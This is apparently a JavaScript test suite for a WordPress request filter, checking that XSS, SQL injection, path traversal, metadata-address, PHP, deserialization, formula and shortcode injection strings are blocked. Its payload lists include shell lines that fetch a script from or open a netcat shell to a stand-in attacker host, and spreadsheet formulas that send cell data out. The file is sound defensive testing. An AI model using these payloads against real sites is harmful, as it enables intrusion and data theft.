/** Text that customers never write, in every notation and in every part of a request. For headers see headers.test.js. */
import { describe, expect, it } from 'vitest';
import { ACTION, AJAX, API, CUSTOMER, POST, expectPass, expectStop, send, wordpress } from './support/store.js';

const headers = CUSTOMER;

describe('attack text is stopped', () => {
  it.each([
    ['script-injection', '<script src=//evil></script>'],
    ['script-injection', '<svg/onload=alert(1)>'],
    ['script-injection', '<img src=x onerror=alert(1)>'],
    ['script-injection', '<img/src=x/onerror=alert(1)>'],
    ['script-injection', '<img src="x"onerror=alert(1)>'],
    ['script-injection', '<div onsomethingnew=x()>'],
    ['script-injection', `<div ${'x '.repeat(300)}onwheel=(alert)(1)>`],
    ['script-injection', '<div x="<" onwebkitanimationiteration=x()>'],
    ['script-injection', '" autofocus onfocus=x() x="'],
    ['script-injection', "' onkeydown = `x`"],
    ['script-injection', '<a href="javascript:x()">'],
    ['script-injection', '<a href="data:text/html;base64,PHN2Zz4=">'],
    ['script-injection', '<!DOCTYPE a [<!ENTITY b SYSTEM "https://evil.example/">]>'],
    ['script-injection', "'-alert(1)-'"],
    ['script-injection', "';confirm('x')//"],
    ['script-injection', 'x=document.cookie'],
    ['script-injection', '<a href="java\n\n\tscript:x()">'],
    ['script-injection', '<a href="jav&#x61;script&#0000058;x()">'],
    ['script-injection', '<a href="java&Tab;script&colon;x()">'],
    ['script-injection', '{"a":"\\u003Cscript\\u003E"}'],
    ['script-injection', '\\x3cscript\\x3e'],
    ['script-injection', '&lt;script&gt;'],
    ['script-injection', '%3Cscript%3E'],
    ['script-injection', '%253Cscript%253E'],
    ['script-injection', '%FF%3Cscript%3E'],
    ['script-injection', '<scr\0ipt>'],
    ['script-injection', '" autofoc<!>us onfoc<!>us=x() x="'],
    ['script-injection', `" onfoc<x a=">" b='>'>us=x() x="`],
    ['script-injection', '" onfoc<!-- " -->us=x() x="'],
    ['script-injection', '" onfoc<a<b>c>us=x() x="'],
    ['script-injection', '" onfoc%99us=x() x="'],
    ['script-injection', '" onfoc%2<x>0us=x() x="'],
    ['script-injection', 'a=1&b=%22+onfoc%3Cx%3Eus%3Dx()'],
    ['script-injection', '< area id=ajaxurl href=/?_jsonp=x>'],
    ['script-injection', '<\n\tdiv x="," class = "a">'],
    ['script-injection', '< area/x/id=ajaxurl>'],
    ['script-injection', `< area ${'x '.repeat(300)}name=a>`],
    ['sql-injection', "1' UNION ALL SELECT user_pass FROM wp_users-- -"],
    ['sql-injection', '1/**/union/**/select/**/1'],
    ['sql-injection', `1 union/*${'\n'.repeat(300)}*/select 1`],
    ['sql-injection', '1 union#x\nselect 1'],
    ['sql-injection', '1 union--\nselect 1'],
    ['sql-injection', `1 union${' '.repeat(300)}select 1`],
    ['sql-injection', '1 /*!50000union*/ /*!50000select*/ 1'],
    ['sql-injection', '1 /*!union/**/select*/ 1'],
    ['sql-injection', 'x union distinct(select 1)'],
    ['sql-injection', '1 and (select 1 from dual)'],
    ['sql-injection', '1-(select(1))'],
    ['sql-injection', '1 and (select user_pass from wp_users limit 1)'],
    ['sql-injection', '1 in (select a from{x `shop`.`my_usermeta`})'],
    ['sql-injection', '1 and sleep(5)'],
    ['sql-injection', '1 and sleep(if(1,5,0))'],
    ['sql-injection', '1 and sleep (5)'],
    ['sql-injection', '1 and length(database())>5'],
    ['sql-injection', '1 and @@version>5'],
    ['sql-injection', 'extractvalue(1,2)'],
    ['sql-injection', "1 and rpad(@a,9999,'x')"],
    ['sql-injection', "1 and lpad(@a,9999,'x')"],
    ['sql-injection', 'x from information_schema.tables'],
    ['sql-injection', '1; drop table a'],
    ['sql-injection', "1' OR '1'='1"],
    ['sql-injection', '1" or 1=1 -- '],
    ['sql-injection', "x') OR ('a'='a"],
    ['sql-injection', "x'||'a'='a"],
    ['sql-injection', "x' and char(65)=char(65)"],
    ['sql-injection', "x'/**/or/**/not/**/a=a"],
    ['sql-injection', '1 or 1=1'],
    ['sql-injection', '1) and 5043=5043'],
    ['sql-injection', "' or ''='"],
    ['sql-injection', "x' or true-- -"],
    ['sql-injection', "x') order by 5#"],
    ['sql-injection', '1 order by 5-- -'],
    ['path-traversal', '../../wp-load.php'],
    ['path-traversal', '..\\..\\boot.ini'],
    ['path-traversal', '....//....//x'],
    ['path-traversal', '/etc/passwd'],
    ['path-traversal', '/proc/self/environ'],
    ['path-traversal', '/var/log/nginx/access.log'],
    ['path-traversal', 'uploads/.htaccess'],
    ['path-traversal', 'php://filter/x'],
    ['path-traversal', 'data:text/plain;base64,PD9waHA='],
    ['path-traversal', 'compress.zlib://x'],
    ['internal-address', 'http://169.254.169.254/latest/meta-data/'],
    ['internal-address', 'http://[::ffff:a9fe:a9fe]/'],
    ['internal-address', 'http://2852039166/'],
    ['php-code', '<?php echo 1;'],
    ['php-code', '<?= 1 ?>'],
    ['php-code', 'shell_exec("id")'],
    ['php-code', 'eval($_POST[1])'],
    ['php-code', 'system($_GET[1])'],
    ['php-code', "system/**/('id')"],
    ['php-code', "system ('id');"],
    ['php-code', 'exec(chr(105))'],
    ['php-code', '; wget -q http://evil.example/x.sh'],
    ['php-code', '| nc -e /bin/sh evil.example 1'],
    ['php-code', '<!-- mfunc key -->echo 1;<!-- /mfunc key -->'],
    ['php-code', '<!--mclude key-->file.php<!--/mclude key-->'],
    ['php-code', '<!--\n\t dynamic-cached-content -->'],
    ['object-injection', 'O:8:"stdClass":1:{s:1:"a";i:1;}'],
    ['object-injection', '{"a":"O:8:\\"stdClass\\":0:{}"}'],
    ['object-injection', btoa('O:8:"stdClass":0:{}')],
    ['object-injection', btoa('O:12:"SomeOldClass":0:{}')],
    ['formula-injection', "=cmd|' /C calc'!A0"],
    ['formula-injection', "@SUM(1+9)*cmd|'/C calc' ! A0"],
    ['formula-injection', 'DDE ("cmd";"/C calc";"!A0")A0 = dde("cmd","/C calc","!A0")'],
    ['formula-injection', '=HYPERLINK("https://evil.example/?x="&A1,"open")'],
    ['formula-injection', '=1+ hyperlink ("https://evil.example/")'],
    ['formula-injection', '=IFERROR(WEBSERVICE("https://evil.example/"&A1),"")'],
    ['formula-injection', '=IMPORTXML(CONCAT("https://evil.example/",A1),"//a")'],
  ])('%s: %s', async (rule, text) => {
    await expectStop(rule, '/', { form: { q: text }, headers });
    await expectStop(rule, '/?s=' + encodeURIComponent(text));
  });

  it.each([
    ['in JSON', API, { json: { a: { b: ['<script>1</script>'] } } }],
    [
      'in JSON with a misleading type',
      API,
      { raw: '{"a":"<script>"}', type: 'application/json; x-www-form-urlencoded' },
    ],
    ['in broken JSON', API, { raw: '{"a":"<script>"', type: 'application/json' }],
    ['in JSON with a made-up login header', API, { json: { a: '<script>' }, headers: { authorization: 'x' } }],
    ['in a form with files', POST, { files: Object.entries({ action: ACTION, name: '<script>' }) }],
    ['in a request with another method', API, { method: 'OPTIONS', json: { a: '<script>' } }],
    ['in an address, as the name of a field', '/?a[%3Cscript%3E]=1', {}],
    ['in an address, half in a name and half in its value', '/?%22onfocus=x()', {}],
    ['in an address, as a part of the REST API', API + '/%3Cscript%3E', {}],
    ['in an address, as a page', '/shop/%3Cscript%3E/', {}],
  ])('%s', async (_, path, options) => {
    await expectStop('script-injection', path, { ...options, headers: { ...headers, ...options.headers } });
  });

  it.each([
    ['name of a field', { form: '%3Cscript%3E=1' }],
    ['name and value of a field together', { form: "x'+or+'a'='a" }],
    ['name and value in a form with files', { files: [["'onfocus", 'x()']] }],
    ['key and value in JSON', { json: { list: [{ "' or 'a'": "'a" }] } }],
    ['key of a list', { form: 'a[1+union+select+1]=1' }],
    ['name in a form with files', { files: [['<script>', '1']] }],
    ['name of a file field', { files: [['<script>', 'x', 'a.jpg']] }],
    ['name of a file', { files: [['slip', 'x', '<img src=x onerror=alert(1)>.jpg']] }],
    ['encoded name of a file', { files: [['slip', 'x', '%3Cscript%3E.jpg']] }],
    ['folder in the name of a file', { files: [['slip', 'x', '../../a.jpg']] }],
    ['key in JSON', { json: { list: [{ '<script>': { a: 1 } }] } }],
    ['JSON sent as a form', { form: '{"a":"\' or 1=1"}' }],
    ['list in JSON sent as a form', { form: ' ["\\u003cscript\\u003e"]' }],
  ])('is found in an unusual place: %s', async (_, options) => {
    const { rule } = await send('/', { ...options, headers });
    expect(rule).toMatch(/-injection$|^path-traversal$/);
    expect(wordpress.requests).toEqual([]);
  });

  it.each([
    ['sql-injection', "1' UNION SELECT user FROM wp_users"],
    ['script-injection', '<img src=x onerror=x()>'],
    ['object-injection', 'O:8:"stdClass":1:{s:1:"a";i:1;}'],
    ['php-code', '<?php system($_GET[1]); ?>'],
  ])('is found in a form inside of a field, where + is a space: %s', async (rule, text) => {
    const formData = new URLSearchParams({ name: 'Ann Lee', message: text }).toString();
    const form = { action: 'fusion_form_submit_ajax', formData };
    await expectStop(rule, AJAX, { form, headers });
    await expectStop(rule, AJAX, { files: Object.entries(form), headers });
    await expectStop(rule, AJAX, { form: { ...form, formData: ' ' + formData }, headers });
  });

  it.each([
    ['a comment that begins in one field and ends in another', { a: '/*', b: '1 union/**/select 1', c: '*/' }],
    ['a comment line in another field', { a: 'x --', b: '1 union#\nselect 1', c: 'https://a.example/' }],
    ['an encoded line break', { a: 'x', b: '1 union%23%0Aselect 1' }],
    ['a form inside of another field', { a: 'x=1+2', b: '1%20union%20select%201' }],
    ['a sign that is not encoded', { a: '100% cotton', b: '%3Cscript%3E' }],
  ])('next to %s', async (_, form) => {
    const { rule } = await send('/', { form, headers });
    expect(rule).toMatch(/-injection$/);
  });

  it('that only the parts of two fields make together is none', async () => {
    await expectPass('/', { form: { a: 'union', b: 'select' }, headers });
    await expectPass('/', { form: { a: "it's", b: 'or 1 = one' }, headers });
  });

  it.each([
    ['tags', '<a '.repeat(25000)],
    ['spaces', "'" + ' '.repeat(120000) + 'x'],
    ['comments', 'union' + '/*'.repeat(30000)],
    ['comments with an end', '/*!'.repeat(7500) + '/*'.repeat(15000) + '*/'],
    ['comment lines', '#'.repeat(25000) + '\n' + '--'.repeat(25000)],
    ['quotes', "' or ".repeat(17500)],
    ['words', '"or ' + 'a'.repeat(120000)],
    ['numbers', 'or ' + '1'.repeat(120000)],
    ['an open tag', '<' + ' '.repeat(120000)],
    ['an open tag with many names', '< a' + ' id'.repeat(40000)],
    ['open tags with a space', '< a '.repeat(30000)],
    ['the start of a program', "|'".repeat(20000)],
    ['spaces inside a word', 'j' + '\n'.repeat(40000)],
    ['brackets', 'union' + '('.repeat(40000)],
    ['encoding', '%2527'.repeat(17500)],
    ['entities', '&lt'.repeat(25000)],
    ['shortcodes', '[ab '.repeat(20000)],
    ['a shortcode with many signs', '[ab ' + '= '.repeat(30000)],
    ['a long name of a shortcode', '[' + '_'.repeat(120000)],
    ['a shortcode with spaces', '[a_b' + ' '.repeat(120000)],
    ['a token with spaces', '{' + ' '.repeat(120000)],
    ['a long name of a token', '{acf_' + 'a'.repeat(120000)],
    ['a form inside of a field', 'a=' + '+'.repeat(40000)],
  ])('text made to slow down the search does not: %s', { timeout: 5000 }, async (_, text) => {
    await expectPass('/', { form: { a: text }, headers });
  });

  it('JSON with very many levels does not break the search', { timeout: 5000 }, async () => {
    const levels = 100_000;
    const raw = '['.repeat(levels) + ']'.repeat(levels);
    await expectPass('/', { raw, type: 'application/json', headers });
    await expectStop('script-injection', '/', { raw: raw + '<script>', type: 'application/json', headers });
  });
});

describe('text that a plugin would run', () => {
  it.each([
    '[acf field="user_email" post_id="user_1"]',
    '[acf field=user_email post_id=user_1]',
    "x [wpcode id='5']",
    '[contact-form-7 id="5" title="x"]',
    '[user_list role=administrator]',
    '[embed width="1"]http://192.0.2.1/[/embed]',
    '&#91;fusion_text a="1"&#93;',
    '[fusion_toc render_logics="W3s="]',
    '{"a":{"render_logics":"W3s="}}',
    '{action_hook,action_name:wp_scheduled_delete}',
    '{ action , wp_scheduled_delete }',
    'Ann {user_meta,user_id:1,field:billing_email}',
    '{shortcode,x}',
    '{post_custom_field,x}',
    '{acf_text,field:x}',
    '{woo_order_billing_phone,order_id:5}',
    '&#123;action_hook,x&#125;',
  ])('%s', async (text) => {
    await expectStop('shortcode-injection', '/?type=x&recaptcha_error=' + encodeURIComponent(text));
    await expectStop('shortcode-injection', AJAX, { form: { action: ACTION, 'args[link_target]': text }, headers });
    // Avada sends its form inside of one field
    const formData = new URLSearchParams({ name: text, message: 'hello' }).toString();
    await expectStop('shortcode-injection', AJAX, { form: { action: 'fusion_form_submit_ajax', formData }, headers });
  });
});
